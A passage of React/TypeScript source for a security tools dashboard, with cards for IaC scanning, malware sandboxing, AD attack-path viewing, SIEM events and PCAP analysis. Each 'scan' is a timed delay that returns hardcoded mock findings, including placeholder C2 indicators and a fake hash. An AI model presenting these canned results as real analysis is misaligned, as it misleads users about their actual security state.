          onDrop={(e) => { e.preventDefault(); setDragOver(false); }}
          className={`border-2 border-dashed rounded-lg p-6 text-center transition-colors cursor-pointer ${
            dragOver 
              ? 'border-emerald-400 bg-emerald-500/10' 
              : 'border-white/10 hover:border-white/20'
          }`}
        >
          <Upload className="h-8 w-8 mx-auto mb-2 text-muted-foreground" />
          <p className="text-sm text-muted-foreground">
            Drop {selectedPlatform === 'android' ? 'APK' : 'IPA'} file or click to browse
          </p>
          <p className="text-xs text-muted-foreground mt-1">
            Max 500MB • Supports .{selectedPlatform === 'android' ? 'apk, xapk' : 'ipa'}
          </p>
        </div>

        {/* Scan Options */}
        <div className="flex flex-wrap gap-2">
          {['Static', 'Dynamic', 'API', 'Permissions'].map((option) => (
            <Badge key={option} variant="outline" className="cursor-pointer hover:bg-white/5 text-xs">
              {option}
            </Badge>
          ))}
        </div>

        {/* Scan Button */}
        <Button 
          onClick={handleScan}
          disabled={isScanning}
          className="w-full bg-gradient-to-r from-emerald-600 to-teal-600 hover:from-emerald-700 hover:to-teal-700"
          size="sm"
        >
          {isScanning ? (
            <>
              <Loader2 className="h-4 w-4 mr-2 animate-spin" />
              Scanning... {Math.round(scanProgress)}%
            </>
          ) : (
            <>
              <ScanLine className="h-4 w-4 mr-2" />
              Start Security Scan
            </>
          )}
        </Button>

        {/* Progress Bar */}
        {isScanning && (
          <Progress value={scanProgress} className="h-2" />
        )}

        {/* Findings */}
        {findings.length > 0 && (
          <ScrollArea className="max-h-[200px]">
            <div className="space-y-2 pt-2 animate-in fade-in duration-300">
              <Separator />
              <div className="flex items-center justify-between">
                <span className="text-xs text-muted-foreground">Vulnerabilities Found</span>
                <SeverityBadge severity={findings.some(f => f.severity === 'critical') ? 'critical' : 'high'} count={findings.length} />
              </div>
              {findings.map((finding) => (
                <div key={finding.id} className="p-2.5 rounded-lg bg-black/30 border-l-2 border-l-red-500">
                  <div className="flex items-start justify-between gap-2">
                    <div className="min-w-0 flex-1">
                      <p className="text-sm font-medium">{finding.title}</p>
                      <p className="text-xs text-muted-foreground mt-0.5 line-clamp-2">{finding.description}</p>
                    </div>
                    <SeverityBadge severity={finding.severity} />
                  </div>
                  <Badge variant="secondary" className="mt-1.5 text-xs">{finding.category}</Badge>
                </div>
              ))}
            </div>
          </ScrollArea>
        )}
      </CardContent>
    </Card>
  );
};

// ============================================================================
// TOOL CARD 5: IaC SCANNER
// ============================================================================

interface IaCScannerCardProps {
  tool: ToolConfig;
}

const IaCScannerCard: React.FC<IaCScannerCardProps> = ({ tool }) => {
  const [iacType, setIacType] = useState('terraform');
  const [codeInput, setCodeInput] = useState(`resource "aws_s3_bucket" "example" {
  bucket = "my-example-bucket"
  acl    = "public-read"
  
  versioning {
    enabled = false
  }
}`);
  const [isScanning, setIsScanning] = useState(false);
  const [vulnerabilities, setVulnerabilities] = useState<IaCVulnerability[]>([]);

  const mockVulns: IaCVulnerability[] = [
    { id: '1', ruleId: 'AWS.S3.BucketPublicRead', severity: 'critical', title: 'S3 Bucket Public Read ACL', description: 'Bucket has public read access configured via ACL', remediation: 'Remove the acl block or set to private', line: 3 },
    { id: '2', ruleId: 'AWS.S3.VersioningDisabled', severity: 'high', title: 'S3 Versioning Disabled', description: 'Bucket versioning is not enabled', remediation: 'Set versioning.enabled = true', line: 5 },
    { id: '3', ruleId: 'AWS.S3.NoEncryption', severity: 'high', title: 'No Encryption Configuration', description: 'Bucket lacks server-side encryption configuration', remediation: 'Add server_side_encryption_configuration block', line: 2 },
  ];

  const handleScan = useCallback(async () => {
    setIsScanning(true);
    
    try {
      await new Promise(resolve => setTimeout(resolve, 2000));
      setVulnerabilities(mockVulns);
    } catch (err) {
      console.error(err);
    } finally {
      setIsScanning(false);
    }
  }, []);

  return (
    <Card className="glass-card-dark hover:shadow-lg transition-all duration-300 group overflow-hidden">
      <ToolCardHeader tool={tool} />
      <CardContent className="space-y-4">
        {/* IaC Type Selector */}
        <Tabs value={iacType} onValueChange={setIacType}>
          <TabsList className="grid grid-cols-4 h-8">
            <TabsTrigger value="terraform" className="text-xs">Terraform</TabsTrigger>
            <TabsTrigger value="cloudformation" className="text-xs hidden sm:flex">CFn</TabsTrigger>
            <TabsTrigger value="kubernetes" className="text-xs">K8s</TabsTrigger>
            <TabsTrigger value="docker" className="text-xs">Docker</TabsTrigger>
          </TabsList>
        </Tabs>

        {/* Code Input */}
        <div className="space-y-2">
          <label className="text-xs font-medium text-muted-foreground flex items-center gap-1.5">
            <CodeXml className="h-3.5 w-3.5" />
            Infrastructure Code
          </label>
          <Textarea
            value={codeInput}
            onChange={(e) => setCodeInput(e.target.value)}
            className="min-h-[100px] font-mono text-sm resize-none"
            spellCheck={false}
          />
        </div>

        {/* Scan Options */}
        <div className="flex items-center gap-4 text-xs">
          <label className="flex items-center gap-2 cursor-pointer">
            <Switch defaultChecked />
            <span>Deep Scan</span>
          </label>
          <label className="flex items-center gap-2 cursor-pointer">
            <Switch />
            <span>Compliance Checks</span>
          </label>
        </div>

        {/* Scan Button */}
        <Button 
          onClick={handleScan}
          disabled={isScanning || !codeInput.trim()}
          className="w-full bg-gradient-to-r from-teal-600 to-cyan-600 hover:from-teal-700 hover:to-cyan-700"
          size="sm"
        >
          {isScanning ? (
            <>
              <Loader2 className="h-4 w-4 mr-2 animate-spin" />
              Scanning IaC...
            </>
          ) : (
            <>
              <Braces className="h-4 w-4 mr-2" />
              Scan for Vulnerabilities
            </>
          )}
        </Button>

        {/* Results */}
        {isScanning && <LoadingSkeleton />}
        
        {vulnerabilities.length > 0 && (
          <div className="space-y-2 animate-in fade-in duration-300">
            <Separator />
            <div className="flex items-center justify-between">
              <span className="text-xs text-muted-foreground">Security Findings</span>
              <div className="flex gap-1">
                {['critical', 'high', 'medium'].filter(s => vulnerabilities.some(v => v.severity === s)).map(s => (
                  <SeverityBadge 
                    key={s} 
                    severity={s as SeverityLevel} 
                    count={vulnerabilities.filter(v => v.severity === s).length} 
                  />
                ))}
              </div>
            </div>
            <ScrollArea className="max-h-[180px]">
              <div className="space-y-2">
                {vulnerabilities.map((vuln) => (
                  <div key={vuln.id} className="p-3 rounded-lg bg-black/30 border-l-2 border-l-orange-500">
                    <div className="flex items-start justify-between gap-2">
                      <div className="min-w-0 flex-1">
                        <p className="text-sm font-medium">{vuln.title}</p>
                        <p className="text-xs text-muted-foreground mt-1">{vuln.description}</p>
                        <div className="flex items-center gap-2 mt-2">
                          <Badge variant="outline" className="text-xs font-mono">{vuln.ruleId}</Badge>
                          {vuln.line && <span className="text-xs text-muted-foreground">Line {vuln.line}</span>}
                        </div>
                      </div>
                      <SeverityBadge severity={vuln.severity} />
                    </div>
                    <details className="group mt-2">
                      <summary className="cursor-pointer text-xs text-teal-400 hover:text-teal-300">
                        View Remediation
                      </summary>
                      <p className="text-xs text-muted-foreground mt-1 p-2 rounded bg-black/30">
                        {vuln.remediation}
                      </p>
                    </details>
                  </div>
                ))}
              </div>
            </ScrollArea>
          </div>
        )}
      </CardContent>
    </Card>
  );
};

// ============================================================================
// TOOL CARD 6: MALWARE SANDBOX
// ============================================================================

interface MalwareSandboxCardProps {
  tool: ToolConfig;
}

const MalwareSandboxCard: React.FC<MalwareSandboxCardProps> = ({ tool }) => {
  const [isAnalyzing, setIsAnalyzing] = useState(false);
  const [analysisPhase, setAnalysisPhase] = useState('');
  const [report, setReport] = useState<MalwareAnalysisReport | null>(null);
  const [dragOver, setDragOver] = useState(false);

  const phases = [
    'Extracting file metadata...',
    'Running static analysis...',
    'Executing in sandbox...',
    'Monitoring system calls...',
    'Analyzing network activity...',
    'Generating report...',
  ];

  const handleUpload = useCallback(async () => {
    setIsAnalyzing(true);
    setReport(null);

    for (const phase of phases) {
      setAnalysisPhase(phase);
      await new Promise(resolve => setTimeout(resolve, 800));
    }

    setReport({
      hash: 'a1b2c3d4e5f6g7h8i9j0k1l2m3n4o5p6',
      fileType: 'PE32+ executable (GUI) x86-64',
      score: 87,
      verdict: 'Malicious',
      behaviors: [
        'Process injection detected',
        'Registry persistence created',
        'C2 communication attempted',
        'Anti-debugging techniques used',
        'Credential harvesting',
      ],
      iocs: [
        { type: 'IP', value: '185.220.101.0' },
        { type: 'Domain', value: 'evil-c2.ru' },
        { type: 'Mutex', value: 'Global\\MalwareMutex123' },
      ],
      networkConnections: [
        { ip: '185.220.101.0', port: 443, protocol: 'HTTPS' },
        { ip: '194.26.51.22', port: 80, protocol: 'HTTP' },
      ],
    });
    setIsAnalyzing(false);
  }, []);

  return (
    <Card className="glass-card-dark hover:shadow-lg transition-all duration-300 group overflow-hidden border-green-500/20">
      <ToolCardHeader tool={tool} />
      <CardContent className="space-y-4">
        {/* Upload Area */}
        <div
          onDragOver={(e) => { e.preventDefault(); setDragOver(true); }}
          onDragLeave={() => setDragOver(false)}
          onDrop={(e) => { e.preventDefault(); setDragOver(false); }}
          className={`border-2 border-dashed rounded-lg p-6 text-center transition-colors cursor-pointer ${
            dragOver 
              ? 'border-green-400 bg-green-500/10' 
              : 'border-white/10 hover:border-white/20'
          }`}
        >
          <Bug className="h-10 w-10 mx-auto mb-2 text-green-400" />
          <p className="text-sm font-medium">Drop malware sample here</p>
          <p className="text-xs text-muted-foreground mt-1">
            PE, ELF, PDF, Office, APK, scripts • Max 50MB
          </p>
        </div>

        {/* Analyze Button */}
        <Button 
          onClick={handleUpload}
          disabled={isAnalyzing}
          className="w-full bg-gradient-to-r from-green-600 to-emerald-600 hover:from-green-700 hover:to-emerald-700"
          size="sm"
        >
          {isAnalyzing ? (
            <>
              <Loader2 className="h-4 w-4 mr-2 animate-spin" />
              {analysisPhase}
            </>
          ) : (
            <>
              <Bug className="h-4 w-4 mr-2" />
              Submit for Analysis
            </>
          )}
        </Button>

        {/* Progress during analysis */}
        {isAnalyzing && (
          <div className="space-y-2">
            <Progress value={(phases.indexOf(analysisPhase) + 1) / phases.length * 100} className="h-2" />
            <p className="text-xs text-center text-muted-foreground">{analysisPhase}</p>
          </div>
        )}

        {/* Report */}
        {report && (
          <div className="space-y-3 animate-in fade-in slide-in-from-bottom-2 duration-300">
            <Separator />
            
            {/* Verdict Header */}
            <div className="flex items-center justify-between p-3 rounded-lg bg-red-500/10 border border-red-500/20">
              <div className="flex items-center gap-3">
                <Skull className="h-8 w-8 text-red-400" />
                <div>
                  <p className="font-semibold text-red-400">{report.verdict}</p>
                  <p className="text-xs text-muted-foreground">{report.fileType}</p>
                </div>
              </div>
              <div className="text-right">
                <p className="text-2xl font-bold text-red-400">{report.score}/100</p>
                <p className="text-xs text-muted-foreground">Threat Score</p>
              </div>
            </div>

            {/* Hash */}
            <div className="flex items-center gap-2 p-2 rounded bg-black/30">
              <Fingerprint className="h-4 w-4 text-muted-foreground" />
              <code className="text-xs font-mono text-muted-foreground truncate">{report.hash}</code>
              <Button variant="ghost" size="icon" className="h-6 w-6 ml-auto shrink-0">
                <Copy className="h-3 w-3" />
              </Button>
            </div>

            {/* Behaviors */}
            <details className="group">
              <summary className="cursor-pointer text-xs font-medium text-muted-foreground hover:text-foreground flex items-center gap-1">
                <ChevronRight className="h-3 w-3 transition-transform group-open:rotate-90" />
                Malicious Behaviors ({report.behaviors.length})
              </summary>
              <ul className="mt-2 space-y-1">
                {report.behaviors.map((behavior, idx) => (
                  <li key={idx} className="flex items-center gap-2 text-xs p-1.5 rounded bg-red-500/5">
                    <Flame className="h-3 w-3 text-red-400" />
                    {behavior}
                  </li>
                ))}
              </ul>
            </details>

            {/* IOCs */}
            <details className="group">
              <summary className="cursor-pointer text-xs font-medium text-muted-foreground hover:text-foreground flex items-center gap-1">
                <ChevronRight className="h-3 w-3 transition-transform group-open:rotate-90" />
                Indicators of Compromise ({report.iocs.length})
              </summary>
              <div className="mt-2 space-y-1">
                {report.iocs.map((ioc, idx) => (
                  <div key={idx} className="flex items-center justify-between text-xs p-1.5 rounded bg-orange-500/5">
                    <Badge variant="outline" className="text-xs">{ioc.type}</Badge>
                    <code className="font-mono text-orange-400">{ioc.value}</code>
                  </div>
                ))}
              </div>
            </details>

            {/* Network Connections */}
            <details className="group">
              <summary className="cursor-pointer text-xs font-medium text-muted-foreground hover:text-foreground flex items-center gap-1">
                <ChevronRight className="h-3 w-3 transition-transform group-open:rotate-90" />
                Network Connections ({report.networkConnections.length})
              </summary>
              <div className="mt-2 space-y-1">
                {report.networkConnections.map((conn, idx) => (
                  <div key={idx} className="flex items-center gap-2 text-xs p-1.5 rounded bg-blue-500/5">
                    <Wifi className="h-3 w-3 text-blue-400" />
                    <code className="font-mono">{conn.ip}:{conn.port}</code>
                    <Badge variant="secondary" className="text-xs">{conn.protocol}</Badge>
                  </div>
                ))}
              </div>
            </details>
          </div>
        )}
      </CardContent>
    </Card>
  );
};

// ============================================================================
// TOOL CARD 7: BLOODHOUND SERVICE
// ============================================================================

interface BloodHoundCardProps {
  tool: ToolConfig;
}

const BloodHoundCard: React.FC<BloodHoundCardProps> = ({ tool }) => {
  const [isImporting, setIsImporting] = useState(false);
  const [selectedNode, setSelectedNode] = useState<BloodHoundNode | null>(null);
  const [nodes] = useState<BloodHoundNode[]>([
    { id: '1', name: 'DOMAIN-ADMIN', type: 'Group', properties: { isAdmin: true, memberCount: 3 }, attackPaths: 12 },
    { id: '2', name: 'SRV-DC01', type: 'Computer', properties: { os: 'Windows Server 2019', isDC: true }, attackPaths: 8 },
    { id: '3', name: 'jsmith', type: 'User', properties: { enabled: true, lastLogon: '2024-01-15' }, attackPaths: 3 },
    { id: '4', name: 'SERVICE-ACCOUNT', type: 'User', properties: { servicePrincipalName: 'SQL/mssql' }, attackPaths: 5 },
  ]);

  const handleImport = useCallback(async () => {
    setIsImporting(true);
    await new Promise(resolve => setTimeout(resolve, 2500));
    setIsImporting(false);
  }, []);

  return (
    <Card className="glass-card-dark hover:shadow-lg transition-all duration-300 group overflow-hidden">
      <ToolCardHeader tool={tool} />
      <CardContent className="space-y-4">
        {/* Import Section */}
        <div className="flex gap-2">
          <Button 
            onClick={handleImport}
            disabled={isImporting}
            variant="outline"
            size="sm"
            className="flex-1"
          >
            {isImporting ? (
              <>
                <Loader2 className="h-4 w-4 mr-2 animate-spin" />
                Importing AD Data...
              </>
            ) : (
              <>
                <Download className="h-4 w-4 mr-2" />
                Import AD Data
              </>
            )}
          </Button>
          <Button variant="outline" size="sm">
            <FolderTree className="h-4 w-4" />
          </Button>
        </div>

        {/* Quick Stats */}
        <div className="grid grid-cols-3 gap-2">
          <div className="text-center p-2 rounded-lg bg-black/30">
            <p className="text-lg font-bold text-blue-400">247</p>
            <p className="text-xs text-muted-foreground">Users</p>
          </div>
          <div className="text-center p-2 rounded-lg bg-black/30">
            <p className="text-lg font-bold text-indigo-400">45</p>
            <p className="text-xs text-muted-foreground">Computers</p>
          </div>
          <div className="text-center p-2 rounded-lg bg-black/30">
            <p className="text-lg font-bold text-red-400">89</p>
            <p className="text-xs text-muted-foreground">Attack Paths</p>
          </div>
        </div>

        {/* Node List */}
        <div className="space-y-2">
          <label className="text-xs font-medium text-muted-foreground flex items-center gap-1.5">
            <Users className="h-3.5 w-3.5" />
            AD Nodes (Click to inspect)
          </label>
          <ScrollArea className="max-h-[160px]">
            <div className="space-y-1">
              {nodes.map((node) => (
                <button
                  key={node.id}
                  onClick={() => setSelectedNode(node)}
                  className={`w-full flex items-center justify-between p-2 rounded-md text-left text-xs transition-colors ${
                    selectedNode?.id === node.id 
                      ? 'bg-blue-500/20 border border-blue-500/30' 
                      : 'bg-black/20 hover:bg-black/30'
                  }`}
                >
                  <div className="flex items-center gap-2 min-w-0">
                    {node.type === 'Group' ? <Users className="h-3.5 w-3.5 text-purple-400" /> :
                     node.type === 'Computer' ? <Monitor className="h-3.5 w-3.5 text-blue-400" /> :
                     <UserCheck className="h-3.5 w-3.5 text-green-400" />}
                    <span className="truncate font-medium">{node.name}</span>
                  </div>
                  <div className="flex items-center gap-2 shrink-0">
                    <Badge variant="secondary" className="text-xs">{node.type}</Badge>
                    {node.attackPaths > 0 && (
                      <Badge variant="outline" className="text-xs text-orange-400">
                        {node.attackPaths} paths
                      </Badge>
                    )}
                  </div>
                </button>
              ))}
            </div>
          </ScrollArea>
        </div>

        {/* Node Details */}
        {selectedNode && (
          <div className="p-3 rounded-lg bg-black/30 border border-blue-500/20 animate-in fade-in duration-200">
            <div className="flex items-center justify-between mb-2">
              <h4 className="text-sm font-semibold">{selectedNode.name}</h4>
              <Badge>{selectedNode.type}</Badge>
            </div>
            <dl className="space-y-1.5 text-xs">
              {Object.entries(selectedNode.properties).map(([key, value]) => (
                <div key={key} className="flex justify-between">
                  <dt className="text-muted-foreground capitalize">{key.replace(/([A-Z])/g, ' $1')}</dt>
                  <dd className="font-mono">{String(value)}</dd>
                </div>
              ))}
            </dl>
            <Button 
              variant="outline" 
              size="sm" 
              className="w-full mt-3 text-xs"
            >
              <Route className="h-3.5 w-3.5 mr-1" />
              Show Attack Paths ({selectedNode.attackPaths})
            </Button>
          </div>
        )}
      </CardContent>
    </Card>
  );
};

// ============================================================================
// TOOL CARD 8: SIEM ENGINE
// ============================================================================

interface SIEMEngineCardProps {
  tool: ToolConfig;
}

const SIEMEngineCard: React.FC<SIEMEngineCardProps> = ({ tool }) => {
  const [events] = useState<SIEMEvent[]>([
    { id: '1', timestamp: new Date(), source: 'Windows Event Log', eventType: '4624', severity: 'info', message: 'Successful login - admin@DOMAIN', correlated: false },
    { id: '2', timestamp: new Date(Date.now() - 60000), source: 'Firewall', eventType: 'CONNECTION', severity: 'high', message: 'Outbound connection to known C2 IP: 185.220.101.0', correlated: true },
    { id: '3', timestamp: new Date(Date.now() - 120000), source: 'IDS', eventType: 'ALERT', severity: 'critical', message: 'SQL Injection attempt detected on webserver01', correlated: true },
    { id: '4', timestamp: new Date(Date.now() - 180000), source: 'AD', eventType: '4728', severity: 'medium', message: 'Member added to Domain Admins group', correlated: true },
    { id: '5', timestamp: new Date(Date.now() - 240000), source: 'Endpoint', eventType: 'PROCESS', severity: 'high', message: 'Suspicious PowerShell execution with encoded command', correlated: false },
  ]);

  const [alertCount] = useState({ critical: 1, high: 2, medium: 1, info: 1 });

  return (
    <Card className="glass-card-dark hover:shadow-lg transition-all duration-300 group overflow-hidden">
      <ToolCardHeader tool={tool} />
      <CardContent className="space-y-4">
        {/* Alert Summary */}
        <div className="grid grid-cols-4 gap-2">
          {(['critical', 'high', 'medium', 'info'] as const).map((sev) => (
            <div key={sev} className={`text-center p-2 rounded-lg ${getSeverityColor(sev)}`}>
              <p className="text-lg font-bold">{alertCount[sev]}</p>
              <p className="text-xs opacity-80 uppercase">{sev}</p>
            </div>
          ))}
        </div>

        {/* Live Indicator */}
        <div className="flex items-center gap-2 px-3 py-1.5 rounded-full bg-emerald-500/10 border border-emerald-500/20">
          <div className="h-2 w-2 rounded-full bg-emerald-400 animate-pulse" />
          <span className="text-xs text-emerald-400 font-medium">Live Event Stream</span>
          <span className="text-xs text-muted-foreground ml-auto">1,247 events/min</span>
        </div>

        {/* Event Filters */}
        <div className="flex gap-2 flex-wrap">
          <Input placeholder="Filter events..." className="h-8 text-xs flex-1" />
          <Select defaultValue="all">
            <SelectTrigger className="h-8 w-28 text-xs">
              <SelectValue />
            </SelectTrigger>
            <SelectContent>
              <SelectItem value="all">All Levels</SelectItem>
              <SelectItem value="critical">Critical</SelectItem>
              <SelectItem value="high">High+</SelectItem>
            </SelectContent>
          </Select>
        </div>

        {/* Event Stream */}
        <ScrollArea className="max-h-[220px]">
          <div className="space-y-1.5">
            {events.map((event) => (
              <div 
                key={event.id} 
                className={`p-2.5 rounded-md text-xs border-l-2 ${
                  event.correlated 
                    ? 'bg-orange-500/5 border-l-orange-500' 
                    : 'bg-black/20 border-l-transparent'
                }`}
              >
                <div className="flex items-start justify-between gap-2">
                  <div className="min-w-0 flex-1">
                    <div className="flex items-center gap-2 mb-1">
                      <SeverityBadge severity={event.severity} />
                      <Badge variant="outline" className="text-xs font-mono">{event.eventType}</Badge>
                      {event.correlated && (
                        <Badge variant="secondary" className="text-xs gap-1">
                          <Zap className="h-2.5 w-2.5" />
                          Correlated
                        </Badge>
                      )}
                    </div>
                    <p className="text-muted-foreground line-clamp-2">{event.message}</p>
                  </div>
                </div>
                <div className="flex items-center gap-2 mt-1.5 text-muted-foreground">
                  <span>{event.source}</span>
                  <span>•</span>
                  <span>{formatTimestamp(event.timestamp)}</span>
                </div>
              </div>
            ))}
          </div>
        </ScrollArea>

        {/* Quick Actions */}
        <div className="flex gap-2">
          <Button variant="outline" size="sm" className="flex-1 text-xs">
            <Bell className="h-3.5 w-3.5 mr-1" />
            Create Alert Rule
          </Button>
          <Button variant="outline" size="sm" className="flex-1 text-xs">
            <BarChart3 className="h-3.5 w-3.5 mr-1" />
            View Dashboard
          </Button>
        </div>
      </CardContent>
    </Card>
  );
};

// ============================================================================
// TOOL CARD 9: PCAP ANALYZER
// ============================================================================

interface PCAPAnalyzerCardProps {
  tool: ToolConfig;
}

const PCAPAnalyzerCard: React.FC<PCAPAnalyzerCardProps> = ({ tool }) => {
  const [isAnalyzing, setIsAnalyzing] = useState(false);
  const [protocolFilter, setProtocolFilter] = useState('all');
  const [packets, setPackets] = useState<PCAPPacket[]>([]);
  const [dragOver, setDragOver] = useState(false);

  const mockPackets: PCAPPacket[] = [
    { id: 1, timestamp: '10:23:45.123', srcIp: '192.168.1.100', dstIp: '8.8.8.8', srcPort: 54321, dstPort: 53, protocol: 'DNS', size: 64 },
    { id: 2, timestamp: '10:23:45.456', srcIp: '192.168.1.100', dstIp: '93.184.216.34', srcPort: 54322, dstPort: 443, protocol: 'TLS', size: 512 },
    { id: 3, timestamp: '10:23:46.789', srcIp: '185.220.101.0', dstIp: '192.168.1.100', srcPort: 4444, dstPort: 54323, protocol: 'TCP', size: 128, threat: { type: 'C2 Beacon', severity: 'critical', description: 'Known C2 infrastructure connection' } },
    { id: 4, timestamp: '10:23:47.012', srcIp: '192.168.1.100', dstIp: '192.168.1.1', srcPort: 54324, dstPort: 67, protocol: 'DHCP', size: 256 },
    { id: 5, timestamp: '10:23:48.345', srcIp: '192.168.1.100', dstIp: '23.45.67.89', srcPort: 54325, dstPort: 80, protocol: 'HTTP', size: 1024, threat: { type: 'Data Exfil', severity: 'high', description: 'Large outbound HTTP POST to suspicious IP' } },
  ];

  const handleUpload = useCallback(async () => {
    setIsAnalyzing(true);
    await new Promise(resolve => setTimeout(resolve, 1800));
    setPackets(mockPackets);
    setIsAnalyzing(false);
  }, []);

  const filteredPackets = useMemo(() => {
    if (protocolFilter === 'all') return packets;
    if (protocolFilter === 'threats') return packets.filter(p => p.threat);
    return packets.filter(p => p.protocol.toLowerCase() === protocolFilter);
  }, [packets, protocolFilter]);

  const threatCount = packets.filter(p => p.threat).length;

  return (
    <Card className="glass-card-dark hover:shadow-lg transition-all duration-300 group overflow-hidden">
      <ToolCardHeader tool={tool} />
      <CardContent className="space-y-4">
        {/* Upload Area */}
        <div
          onDragOver={(e) => { e.preventDefault(); setDragOver(true); }}
          onDragLeave={() => setDragOver(false)}
          onDrop={(e) => { e.preventDefault(); setDragOver(false); }}
          className={`border-2 border-dashed rounded-lg p-4 text-center transition-colors cursor-pointer ${
            dragOver 
              ? 'border-sky-400 bg-sky-500/10' 
              : 'border-white/10 hover:border-white/20'
          }`}
        >
          <Network className="h-6 w-6 mx-auto mb-1.5 text-muted-foreground" />
          <p className="text-xs text-muted-foreground">
            Drop PCAP file or click to browse
          </p>
        </div>

        {/* Analyze Button */}
        <Button 
          onClick={handleUpload}
          disabled={isAnalyzing}
          className="w-full bg-gradient-to-r from-sky-600 to-blue-600 hover:from-sky-700 hover:to-blue-700"
          size="sm"
        >
          {isAnalyzing ? (
            <>
              <Loader2 className="h-4 w-4 mr-2 animate-spin" />
              Analyzing Packets...
            </>
          ) : (
            <>
              <Wifi className="h-4 w-4 mr-2" />
              Analyze Capture
            </>
          )}
        </Button>

        {/* Stats */}
        {packets.length > 0 && (
          <div className="grid grid-cols-3 gap-2 text-center">
            <div className="p-2 rounded-lg bg-black/30">
              <p className="text-sm font-bold text-sky-400">{packets.length}</p>
              <p className="text-xs text-muted-foreground">Packets</p>
            </div>
            <div className="p-2 rounded-lg bg-black/30">
              <p className="text-sm font-bold text-blue-400">{new Set(packets.map(p => p.protocol)).size}</p>
              <p className="text-xs text-muted-foreground">Protocols</p>
            </div>
            <div className="p-2 rounded-lg bg-red-500/10">
              <p className="text-sm font-bold text-red-400">{threatCount}</p>
              <p className="text-xs text-muted-foreground">Threats</p>
            </div>
          </div>
        )}

        {/* Protocol Filter */}
        {packets.length > 0 && (
          <div className="flex gap-1 flex-wrap">
            {['all', 'threats', 'tcp', 'udp', 'dns', 'http', 'tls'].map((proto) => (
              <button
                key={proto}
                onClick={() => setProtocolFilter(proto)}
                className={`px-2 py-1 rounded text-xs font-medium transition-colors ${
                  protocolFilter === proto 
                    ? 'bg-sky-500/20 text-sky-400' 
                    : 'bg-black/20 text-muted-foreground hover:text-foreground'
                }`}
              >
                {proto.charAt(0).toUpperCase() + proto.slice(1)}
                {proto === 'threats' && threatCount > 0 && ` (${threatCount})`}
              </button>
            ))}
          </div>
        )}

        {/* Packet List */}
        {filteredPackets.length > 0 && (
          <ScrollArea className="max-h-[200px]">
            <div className="space-y-1">
              {filteredPackets.map((packet) => (
                <div 
                  key={packet.id}
                  className={`p-2 rounded-md text-xs font-mono ${
                    packet.threat 
                      ? 'bg-red-500/10 border border-red-500/20' 
                      : 'bg-black/20 hover:bg-black/30'
                  }`}
                >
                  <div className="flex items-center justify-between">
                    <div className="flex items-center gap-2">
                      <span className="text-muted-foreground">{packet.timestamp}</span>
                      <Badge variant="outline" className="text-xs">{packet.protocol}</Badge>
                    </div>
                    <span className="text-muted-foreground">{packet.size} bytes</span>
                  </div>
                  <div className="flex items-center gap-2 mt-1 text-muted-foreground">
                    <span className="text-sky-400">{packet.srcIp}:{packet.srcPort}</span>
                    <ArrowUpRight className="h-3 w-3" />
                    <span className="text-orange-400">{packet.dstIp}:{packet.dstPort}</span>
                  </div>
                  {packet.threat && (
                    <div className="mt-1.5 p-1.5 rounded bg-red-500/10 flex items-center gap-2">
                      <AlertTriangle className="h-3 w-3 text-red-400" />
                      <span className="text-red-400 font-sans">{packet.threat.type}</span>
                      <SeverityBadge severity={packet.threat.severity} />
                    </div>
                  )}
                </div>
              ))}
            </div>
          </ScrollArea>
        )}

        {isAnalyzing && <LoadingSkeleton />}
      </CardContent>
    </Card>
  );
};

// ============================================================================
// MAIN COMPONENT: P0 TOOLS DASHBOARD
// ============================================================================

export interface P0ToolsDashboardProps {
  /** Optional class name for styling */
  className?: string;
  /** Whether to show all tools or allow filtering */
  showFilters?: boolean;
  /** Initial category filter */
  initialCategory?: ToolCategory | 'all';
}

export const P0ToolsDashboard: React.FC<P0ToolsDashboardProps> = ({
  className,
  showFilters = true,
  initialCategory = 'all',
}) => {
  const [categoryFilter, setCategoryFilter] = useState<ToolCategory | 'all'>(initialCategory);
  const [searchQuery, setSearchQuery] = useState('');
  const [showOfflineOnly, setShowOfflineOnly] = useState(false);

  // Filter tools based on current filters
  const filteredTools = useMemo(() => {
    let result = P0_TOOLS;

    // Category filter
    if (categoryFilter !== 'all') {
      result = result.filter(tool => tool.category === categoryFilter);
    }

    // Search filter
    if (searchQuery.trim()) {
      const query = searchQuery.toLowerCase();
      result = result.filter(tool =>
        tool.name.toLowerCase().includes(query) ||
        tool.description.toLowerCase().includes(query) ||
        tool.features.some(f => f.toLowerCase().includes(query))
      );
    }

    // Status filter
    if (showOfflineOnly) {
      result = result.filter(tool => tool.status === 'offline');
    }

    return result;
  }, [categoryFilter, searchQuery, showOfflineOnly]);

  // Statistics
  const stats = useMemo(() => {
    const online = P0_TOOLS.filter(t => t.status === 'online').length;
    const running = P0_TOOLS.filter(t => t.status === 'running').length;
    const offline = P0_TOOLS.filter(t => t.status === 'offline').length;
    return { total: P0_TOOLS.length, online, running, offline };
  }, []);

  // Render appropriate card component based on tool ID
  const renderToolCard = (tool: ToolConfig) => {
    switch (tool.id) {
      case 'jwt-oauth-tester':
        return <JWTOAuthTesterCard key={tool.id} tool={tool} />;
      case 'osint-framework':
        return <OSINTFrameworkCard key={tool.id} tool={tool} />;
      case 'c2-framework-lite':
        return <C2FrameworkCard key={tool.id} tool={tool} />;
      case 'mobile-scanner':
        return <MobileScannerCard key={tool.id} tool={tool} />;
      case 'iac-scanner':
        return <IaCScannerCard key={tool.id} tool={tool} />;
      case 'malware-sandbox':
        return <MalwareSandboxCard key={tool.id} tool={tool} />;
      case 'bloodhound-service':
        return <BloodHoundCard key={tool.id} tool={tool} />;
      case 'siem-engine':
        return <SIEMEngineCard key={tool.id} tool={tool} />;
      case 'pcap-analyzer':
        return <PCAPAnalyzerCard key={tool.id} tool={tool} />;
      default:
        return null;
    }
  };

  return (
    <div className={`space-y-6 ${className || ''}`}>
      {/* ================================================================== */}
      {/* HEADER SECTION */}
      {/* ================================================================== */}
      <div className="space-y-4">
        {/* Title Row */}
        <div className="flex flex-col sm:flex-row sm:items-center sm:justify-between gap-4">
          <div className="flex items-center gap-3">
            <div className="p-3 rounded-xl bg-gradient-to-br from-red-500 via-purple-500 to-blue-500 shadow-lg">
              <ShieldAlert className="h-6 w-6 text-white" />
            </div>
            <div>
              <h2 className="text-2xl font-bold tracking-tight">P0 Critical Security Tools</h2>
              <p className="text-sm text-muted-foreground">
                Enterprise-grade offensive, defensive, and analysis capabilities
              </p>
            </div>
          </div>
          
          {/* Quick Actions */}
          <div className="flex items-center gap-2">
            <Button variant="outline" size="sm" className="gap-2">
              <RefreshCw className="h-4 w-4" />
              Refresh All
            </Button>
